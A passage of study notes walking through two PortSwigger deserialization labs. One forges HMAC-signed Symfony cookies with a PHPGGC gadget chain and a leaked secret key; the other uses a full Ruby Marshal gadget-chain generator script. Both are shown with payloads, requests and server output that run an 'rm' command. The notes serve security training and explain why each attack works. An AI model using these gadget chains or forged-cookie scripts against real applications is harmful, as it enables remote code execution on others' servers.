**Goal:** To solve the lab, identify the target framework, then use a third-party tool to generate a malicious serialized object containing a remote code execution payload. Then work out how to generate a valid signed cookie containing your malicious object. Finally, pass this into the website to delete the `morale.txt` file from Carlos's home directory.

**Analysis:**

After logging in as `wiener:peter`, the `session` cookie is a URL-encoded JSON object with two fields: `token` and `sig_hmac_sha1`.

```json
{"token":"Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJ0eWZnd2lzbzB6MWUzbGd6cGtpMGJiZ3FycmZpcGVseSI7fQ==","sig_hmac_sha1":"124afb52b021642377e9ca0408460e3dce71439d"}
```

The `token` is a Base64-encoded PHP serialized object. Decoding it gives:

```decode
O:4:"User":2:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"tyfgwiso0z1e3lgzpki0bbgqrrfipely";}
```

So the cookie format is:

- `token` = Base64 serialized PHP object (the data that gets passed to `unserialize()`).
- `sig_hmac_sha1` = HMAC-SHA1 signature of the `token` string, using a server-side secret key.

Because the token is signed, we cannot simply edit the serialized object like in the earlier labs. If we change the token, the signature no longer matches, and the server raises an exception.

Step 1 - Identify the framework. We modify the token (for example decode it, change a value, and re-encode it) and send the request. The error message leaks useful information:

- `Signature does not match session`
- `Symfony Version: 4.3.6`
- A developer comment discloses a debug file at `/cgi-bin/phpinfo.php`

Step 2 - Request `/cgi-bin/phpinfo.php`. This phpinfo page leaks environment variables, including the `SECRET_KEY` used for signing. In our instance it was:

```text
SECRET_KEY = dkvk6cye7ljo7ytp6g28fxwj0rcn37dj
```

Now we have both pieces we need:

1. The framework and version (`Symfony 4.3.6`) so we can pick a matching gadget chain.
2. The signing key (`SECRET_KEY`) so we can sign our own malicious token.

We can confirm the signing scheme is correct by recomputing the original signature:

```python
hmac_sha1(original_token, SECRET_KEY) == "124afb52b021642377e9ca0408460e3dce71439d"  # True
```

**Exploitation:**

1. Download PHPGGC (PHP Generic Gadget Chains), the PHP equivalent of ysoserial:

```bash
git clone https://github.com/ambionics/phpggc.git
cd phpggc
```

2. List the available Symfony gadget chains and pick one that matches Symfony 4.3.6:

```bash
php phpggc -l | grep -i symfony
```

`Symfony/RCE4` targets Symfony `3.4.0-34, 4.2.0-11, 4.3.0-7`, which includes `4.3.6`.

3. Generate the malicious serialized payload and Base64-encode it:

```bash
php phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0
```

The token we generated was:

```base64
Tzo0NzoiU3ltZm9ueVxDb21wb25lbnRcQ2FjaGVcQWRhcHRlclxUYWdBd2FyZUFkYXB0ZXIiOjI6e3M6NTc6IgBTeW1mb255XENvbXBvbmVudFxDYWNoZVxBZGFwdGVyXFRhZ0F3YXJlQWRhcHRlcgBkZWZlcnJlZCI7YToxOntpOjA7TzozMzoiU3ltZm9ueVxDb21wb25lbnRcQ2FjaGVcQ2FjaGVJdGVtIjoyOntzOjExOiIAKgBwb29sSGFzaCI7aToxO3M6MTI6IgAqAGlubmVySXRlbSI7czoyNjoicm0gL2hvbWUvY2FybG9zL21vcmFsZS50eHQiO319czo1MzoiAFN5bWZvbnlcQ29tcG9uZW50XENhY2hlXEFkYXB0ZXJcVGFnQXdhcmVBZGFwdGVyAHBvb2wiO086NDQ6IlN5bWZvbnlcQ29tcG9uZW50XENhY2hlXEFkYXB0ZXJcUHJveHlBZGFwdGVyIjoyOntzOjU0OiIAU3ltZm9ueVxDb21wb25lbnRcQ2FjaGVcQWRhcHRlclxQcm94eUFkYXB0ZXIAcG9vbEhhc2giO2k6MTtzOjU4OiIAU3ltZm9ueVxDb21wb25lbnRcQ2FjaGVcQWRhcHRlclxQcm94eUFkYXB0ZXIAc2V0SW5uZXJJdGVtIjtzOjQ6ImV4ZWMiO319Cg==
```

Important: the payload ends with `Cg==`, which is Base64 for a newline. That newline is part of the token string and must be signed exactly as-is.

4. Sign the Base64 token using the leaked `SECRET_KEY`. You can use the official PHP script:

```php
<?php
$object = "BASE64-FROM-PHPGGC";
$secretKey = "LEAKED-SECRET-KEY-FROM-PHPINFO.PHP";
$cookie = urlencode('{"token":"' . $object . '","sig_hmac_sha1":"' . hash_hmac('sha1', $object, $secretKey) . '"}');
echo $cookie;
?>
```

Or the same thing in Python:

```python
import hmac, hashlib, json, urllib.parse

token = open("phpggc_payload.b64").read().strip()
secret = "dkvk6cye7ljo7ytp6g28fxwj0rcn37dj"

sig = hmac.new(secret.encode(), token.encode(), hashlib.sha1).hexdigest()
cookie = json.dumps({"token": token, "sig_hmac_sha1": sig}, separators=(",", ":"))
print(urllib.parse.quote(cookie, safe=""))
```

Our new signature was:

```text
ba1fa21d3dcbe808f42de4687ca9fbff7b09d88d
```

5. Send a request with the forged, signed cookie:

```request
GET /my-account?id=wiener HTTP/2
Host: 0a0c007e03a3f6788062621900310093.web-security-academy.net
Cookie: session=<URL-encoded signed JSON cookie>
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Referer: https://0a0c007e03a3f6788062621900310093.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

```response
HTTP/2 500 Internal Server Error
...
<h4>Congratulations, you solved the lab!</h4>
```

The server verifies the HMAC (valid because we signed with the real key), then calls `unserialize()` on the token. The Symfony gadget chain in the serialized object executes `exec("rm /home/carlos/morale.txt")`, deleting Carlos's file. The 500 error is expected because the injected object is not the normal `User` object the app expects, but the command has already run.

Beginner explanation - why this works:

- The application trusts the serialized object from the cookie. Signing the token is supposed to stop tampering, but only if the signing key stays secret.
- The `SECRET_KEY` leaked through the public debug endpoint `/cgi-bin/phpinfo.php`, so we can create our own valid signature for any token. The signature check no longer protects the app.
- We do not need to write a PHP gadget chain by hand. PHPGGC ships ready-made chains for many frameworks. We only need to pick the chain that matches the target framework/version (`Symfony/RCE4` -> Symfony 4.3.x).
- The gadget chain is a crafted object graph made from classes already loaded by Symfony. During `unserialize()` (or when the object is destroyed via `__destruct`), methods in those classes call each other and eventually reach `exec()` with our command string.
- In short: leaked signing key + pre-built gadget chain for the correct framework = arbitrary command execution (RCE).

Note: you can also verify the signing logic before sending by recomputing the signature of the original cookie token and confirming it equals the original `sig_hmac_sha1` value.

### Lab 7: Exploiting Ruby deserialization using a documented gadget chain

**Goal:** To solve the lab, find a documented Ruby deserialization gadget chain, use it to generate a malicious serialized ("marshaled") Ruby object containing a remote code execution payload, and pass it into the website to delete the `morale.txt` file from Carlos's home directory.

**Analysis:**

After logging in as `wiener:peter`, the `session` cookie is a Base64-encoded value that starts with `BAhv`.

```cookie
Cookie: session=BAhvOglVc2VyBzoOQHVzZXJuYW1lSSILd2llbmVyBjoGRUY6EkBhY2Nlc3NfdG9rZW5JIiVrYzRrcGNybmhvamRncTNkNzBzM3VheDFoM2syc3pqYwY7B0YK
```

Decoding the Base64 value and looking at the raw bytes:

```bash
echo -n 'BAhvOglVc2VyBzoOQHVzZXJuYW1lSSILd2llbmVyBjoGRUY6EkBhY2Nlc3NfdG9rZW5JIiVrYzRrcGNybmhvamRncTNkNzBzM3VheDFoM2syc3pqYwY7B0YK' | base64 -d | xxd
```

```hex
00000000: 0408 6f3a 0955 7365 7207 3a0e 4075 7365  ..o:.User.:.@use
00000010: 726e 616d 6549 220b 7769 656e 6572 063a  rnameI".wiener.:
00000020: 0645 463a 1240 6163 6365 7373 5f74 6f6b  .EF:.@access_tok
00000030: 656e 4922 256b 6334 6b70 6372 6e68 6f6a  enI"%kc4kpcrnhoj
00000040: 6467 7133 6437 3073 3375 6178 3168 336b  dgq3d70s3uax1h3k
00000050: 3273 7a6a 6306 3b07 460a                 2szjc.;.F.
```

The leading bytes `04 08` are the Ruby Marshal format version header. Every `Marshal.dump` output starts with these bytes. The rest decodes to a Ruby object:

```ruby
\x04\x08o:\tUser\x07:\x0e@usernameI"\x0bwiener\x06:\x06EF:\x12@access_tokenI"%kc4kpcrnhojdgq3d70s3uax1h3k2szjc\x06;\x07F\n
```

In readable form, this is an instance of the application's `User` class with two instance variables:

- `@username = "wiener"`
- `@access_token = "kc4kpcrnhojdgq3d70s3uax1h3k2szjc"`

This tells us:

- The backend is Ruby (the cookie is a Ruby Marshal object).
- The `session` cookie is passed to `Marshal.load` after Base64 decoding.
- The application trusts attacker-controlled serialized objects, which is the dangerous pattern.

`Marshal.load` does not just rebuild plain data. It reconstructs live Ruby objects, sets their instance variables, and invokes special methods such as `marshal_load` / `init_with`. If any loaded Ruby class has a method that does something dangerous with attacker-controlled instance variables, we can chain those classes together to reach `Kernel.system` or `exec`. This is called a gadget chain.

The lab hint says to search for "ruby deserialization gadget chain". There are two well-known documented chains:

1. The older `Gem::StubSpecification` chain published by elttam. This stopped working in Ruby 2.7 because `Kernel#open` was changed to `File.open` and no longer executes `|command` strings.
2. The newer universal chain published by William Bowling (`vakzz`) on devcraft.io: **"Universal Deserialisation Gadget for Ruby 2.x-3.x"**. It works on Ruby 2.x up to 3.0.2 and uses only default Ruby/RubyGems classes.

Server error traces later revealed `/usr/lib/ruby/2.7.0/...`, so the target is Ruby 2.7 and the vakzz universal chain is the correct choice.

Gadget chain concept (simplified):

```
Marshal.load()
  -> Gem::Requirement#marshal_load
  -> Gem::Package::TarReader#each
  -> Gem::Package::TarHeader.from
  -> Net::BufferedIO#read
  -> Net::BufferedIO#LOG
  -> Net::WriteAdapter#<<
  -> Gem::RequestSet#resolve
  -> Net::WriteAdapter#<< (again)
  -> Kernel.system("rm /home/carlos/morale.txt")
```

**Exploitation:**

1. Log in as `wiener:peter`, capture a request to `/my-account` in Burp Repeater, and notice that the `session` cookie is a Base64-encoded Marshal object starting with `BAhv`.

2. Search online for "ruby deserialization gadget chain" and open the `vakzz` article **"Universal Deserialisation Gadget for Ruby 2.x-3.x"** on `devcraft.io`. It contains a complete Ruby script that builds the gadget chain.

3. Save the generator script as `ruby_gen.rb`:

```ruby
#!/usr/bin/env ruby
require 'base64'

cmd = ARGV[0] or abort "usage: ruby_gen.rb '<command>'"

# Autoload the required classes
Gem::SpecFetcher
Gem::Installer

# prevent the payload from running when we Marshal.dump it
module Gem
  class Requirement
    def marshal_dump
      [@requirements]
    end
  end
end

wa1 = Net::WriteAdapter.new(Kernel, :system)

rs = Gem::RequestSet.allocate
rs.instance_variable_set('@sets', wa1)
rs.instance_variable_set('@git_set', cmd)

wa2 = Net::WriteAdapter.new(rs, :resolve)

i = Gem::Package::TarReader::Entry.allocate
i.instance_variable_set('@read', 0)
i.instance_variable_set('@header', "aaa")

n = Net::BufferedIO.allocate
n.instance_variable_set('@io', i)
n.instance_variable_set('@debug_output', wa2)

t = Gem::Package::TarReader.allocate
t.instance_variable_set('@io', n)

r = Gem::Requirement.allocate
r.instance_variable_set('@requirements', t)

payload = Marshal.dump([Gem::SpecFetcher, Gem::Installer, r])
puts Base64.strict_encode64(payload)
```

4. Run the script with Ruby 2.7 to generate the Base64 payload for the command `rm /home/carlos/morale.txt`. We used a Ruby 2.7 container because Ruby was not installed locally:

```bash
docker run --rm -v "$PWD":/work -w /work ruby:2.7-alpine \
  ruby ruby_gen.rb 'rm /home/carlos/morale.txt' | tr -d '\n' > ruby_payload.b64
cat ruby_payload.b64
```

The generated payload was:

```base64
BAhbCGMVR2VtOjpTcGVjRmV0Y2hlcmMTR2VtOjpJbnN0YWxsZXJVOhVHZW06OlJlcXVpcmVtZW50WwZvOhxHZW06OlBhY2thZ2U6OlRhclJlYWRlcgY6CEBpb286FE5ldDo6QnVmZmVyZWRJTwc7B286I0dlbTo6UGFja2FnZTo6VGFyUmVhZGVyOjpFbnRyeQc6CkByZWFkaQA6DEBoZWFkZXJJIghhYWEGOgZFVDoSQGRlYnVnX291dHB1dG86Fk5ldDo6V3JpdGVBZGFwdGVyBzoMQHNvY2tldG86FEdlbTo6UmVxdWVzdFNldAc6CkBzZXRzbzsOBzsPbQtLZXJuZWw6D0BtZXRob2RfaWQ6C3N5c3RlbToNQGdpdF9zZXRJIh9ybSAvaG9tZS9jYXJsb3MvbW9yYWxlLnR4dAY7DFQ7EjoMcmVzb2x2ZQ==
```

5. Send the request to Burp Repeater, replace the original `session` cookie with the generated Base64 payload, and send it:

```request
GET /my-account HTTP/2
Host: 0ab500ad0452f682803912e2005b009a.web-security-academy.net
Cookie: session=BAhbCGMVR2VtOjpTcGVjRmV0Y2hlcmMTR2VtOjpJbnN0YWxsZXJVOhVHZW06OlJlcXVpcmVtZW50WwZvOhxHZW06OlBhY2thZ2U6OlRhclJlYWRlcgY6CEBpb286FE5ldDo6QnVmZmVyZWRJTwc7B286I0dlbTo6UGFja2FnZTo6VGFyUmVhZGVyOjpFbnRyeQc6CkByZWFkaQA6DEBoZWFkZXJJIghhYWEGOgZFVDoSQGRlYnVnX291dHB1dG86Fk5ldDo6V3JpdGVBZGFwdGVyBzoMQHNvY2tldG86FEdlbTo6UmVxdWVzdFNldAc6CkBzZXRzbzsOBzsPbQtLZXJuZWw6D0BtZXRob2RfaWQ6C3N5c3RlbToNQGdpdF9zZXRJIh9ybSAvaG9tZS9jYXJsb3MvbW9yYWxlLnR4dAY7DFQ7EjoMcmVzb2x2ZQ==
User-Agent: Mozilla/5.0
Accept: text/html,*/*
```

6. The server responds with `HTTP/2 500 Internal Server Error` and a Ruby error trace:

```response
HTTP/2 500 Internal Server Error

Internal Server Error

sh: 1: reading: not found
rm: cannot remove '/home/carlos/morale.txt': No such file or directory
/usr/lib/ruby/2.7.0/net/protocol.rb:458:in `system': no implicit conversion of nil into String (TypeError)
	from /usr/lib/ruby/2.7.0/net/protocol.rb:458:in `write'
	from /usr/lib/ruby/2.7.0/net/protocol.rb:464:in `<<'
	from /usr/lib/ruby/2.7.0/rubygems/request_set.rb:400:in `resolve'
	from /usr/lib/ruby/2.7.0/net/protocol.rb:458:in `write'
	from /usr/lib/ruby/2.7.0/net/protocol.rb:464:in `<<'
	from /usr/lib/ruby/2.7.0/net/protocol.rb:319:in `LOG'
	from /usr/lib/ruby/2.7.0/net/protocol.rb:152:in `read'
	from /usr/lib/ruby/2.7.0/rubygems/package/tar_header.rb:103:in `from'
	from /usr/lib/ruby/2.7.0/rubygems/package/tar_reader.rb:61:in `each'
	from /usr/lib/ruby/2.7.0/rubygems/requirement.rb:297:in `fix_syck_default_key_in_requirements'
	from /usr/lib/ruby/2.7.0/rubygems/requirement.rb:207:in `marshal_load'
```

The `500` response is expected, and in fact confirms the chain fired. The traceback reads bottom-up:

```
Gem::Requirement#marshal_load
  -> Gem::Package::TarReader#each
  -> Gem::Package::TarHeader.from
  -> Net::BufferedIO#read
  -> Net::BufferedIO#LOG
  -> Net::WriteAdapter#<<
  -> Gem::RequestSet#resolve
  -> Kernel.system
```

The command `rm /home/carlos/morale.txt` executed during deserialization, then the malformed object caused a `TypeError` because the application expected a normal `User` object. The lab is marked as solved. (On a second request the output says `rm: cannot remove ... No such file or directory` because the file was already deleted by the first request.)

Beginner explanation - why this works:

- The session cookie is just Base64, not encryption. Anyone can decode it, understand the Marshal structure, and craft a new one.
- The application calls `Marshal.load` on the cookie. Ruby's Marshal format is meant for trusted local data, not for client-controlled cookies. It can rebuild arbitrary Ruby objects, not just the `User` class.
- The documented gadget chain is made entirely of ordinary classes already shipped with Ruby and RubyGems. No malicious code is uploaded. We only control the instance variables of those existing classes.
- First, the array `[Gem::SpecFetcher, Gem::Installer, r]` forces RubyGems to load the needed classes. Then `r` is a `Gem::Requirement` whose `@requirements` points to a `Gem::Package::TarReader`.
- That `TarReader` has `@io = Net::BufferedIO`, and the `BufferedIO` has `@io = TarReader::Entry` and `@debug_output = Net::WriteAdapter.new(request_set, :resolve)`.
- When `Gem::Requirement#marshal_load` runs during `Marshal.load`, it iterates over `@requirements`, calling `TarReader#each`. That calls `TarHeader.from(@io)`, which calls `Net::BufferedIO#read(512)`.
- `read` calls `LOG`, which executes `@debug_output << message`. `Net::WriteAdapter#<<` calls `@socket.__send__(@method_id, str)`. Here `@socket` is our `Gem::RequestSet` and `@method_id` is `:resolve`, so it calls `request_set.resolve(message)`.
- Inside `Gem::RequestSet#resolve`, there are two `@sets << ...` calls. `@sets` is another `Net::WriteAdapter` wrapping `Kernel` with method `:system`.
  - The first call runs `Kernel.system("reading 512 bytes...")`, which produces the harmless `sh: 1: reading: not found` line.
  - The second call runs `Kernel.system(@git_set)`, and we set `@git_set` to `"rm /home/carlos/morale.txt"`. This is the real command.
- The script overrides `Gem::Requirement#marshal_dump` so that `Marshal.dump` in our generator does not trigger the chain on our own machine while building the payload.
- The older `Gem::StubSpecification` chain fails on Ruby 2.7 because it was patched, which is why choosing the documented chain that matches the target Ruby version matters. The error traceback tells us Ruby 2.7 is in use.

## References

### Provided Study Sources

1. [HTB Academy - Introduction to Deserialization Attacks](https://academy.hackthebox.com/module/details/169) - serialization basics (PHP and Python), identifying vulnerable code, PHP object injection and magic methods, PHAR deserialization, PHPGGC, Python Pickle/JSONPickle/YAML exploitation, PEAS, patching/HMACs, and safe data formats.
2. [py-us3r - Burp Suite Certified Practitioner Roadmap (BSCP)](https://py-us3r.github.io/bscp-roadmap-bscproadmap/) - recommended PortSwigger labs and study approach.
3. [DingyShark - BurpSuiteCertifiedPractitioner notes](https://github.com/DingyShark/BurpSuiteCertifiedPractitioner#insecure-deserialization) - Java Deserialization Scanner, `ysoserial`, and lab approach notes.
4. [botesjuan - Burp-Suite-Certified-Practitioner-Exam-Study notes](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study#deserialization) - practice-exam `admin-prefs` cookie workflow, `ysoserial`/OASTIFY exfiltration, Symfony HMAC-SHA1 signing with PHPGGC, and `CustomTemplate` source disclosure.

### PortSwigger

5. [PortSwigger - Insecure Deserialization](https://portswigger.net/web-security/deserialization)
6. [PortSwigger - Exploiting insecure deserialization vulnerabilities](https://portswigger.net/web-security/deserialization/exploiting)
7. [PortSwigger Lab - Modifying serialized objects](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-modifying-serialized-objects)
8. [PortSwigger Lab - Modifying serialized data types](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-modifying-serialized-data-types)
9. [PortSwigger Lab - Using application functionality to exploit insecure deserialization](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-using-application-functionality-to-exploit-insecure-deserialization)
10. [PortSwigger Lab - Arbitrary object injection in PHP](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-arbitrary-object-injection-in-php)
11. [PortSwigger Lab - Exploiting Java deserialization with Apache Commons](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-java-deserialization-with-apache-commons)
12. [PortSwigger Lab - Exploiting PHP deserialization with a pre-built gadget chain](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-php-deserialization-with-a-pre-built-gadget-chain)
13. [PortSwigger Lab - Exploiting Ruby deserialization using a documented gadget chain](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-ruby-deserialization-using-a-documented-gadget-chain)

### Tools, Documentation & Further Reading

14. [ysoserial](https://github.com/frohoff/ysoserial) - Java deserialization payload generator.
15. [PHPGGC - PHP Generic Gadget Chains](https://github.com/ambionics/phpggc) - PHP deserialization and PHAR gadget-chain generator.
16. [PEAS - Python Deserialization Attack Payload Generator](https://github.com/j0lt-github/python-deserialization-attack-payload-generator)
17. [William Bowling (vakzz) - Universal Deserialisation Gadget for Ruby 2.x-3.x](https://devcraft.io/2021/01/07/universal-deserialisation-gadget-for-ruby-2-x-3-x.html)
18. [PHP Manual - Serialization](https://www.php.net/manual/en/language.oop5.serialization.php) and [Magic Methods](https://www.php.net/manual/en/language.oop5.magic.php)
19. [Python Documentation - pickle](https://docs.python.org/3/library/pickle.html)
20. [OWASP Top 10 A08:2021 - Software and Data Integrity Failures](https://owasp.org/Top10/A08_2021-Software_and_Data_Integrity_Failures/)
21. [OWASP Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
22. [Java Deserialization Scanner](https://github.com/federicodotta/Java-Deserialization-Scanner) and [Freddy](https://portswigger.net/bappstore/ae1cce0c6d6c47528b4af35faebc3ab3) Burp Suite extensions


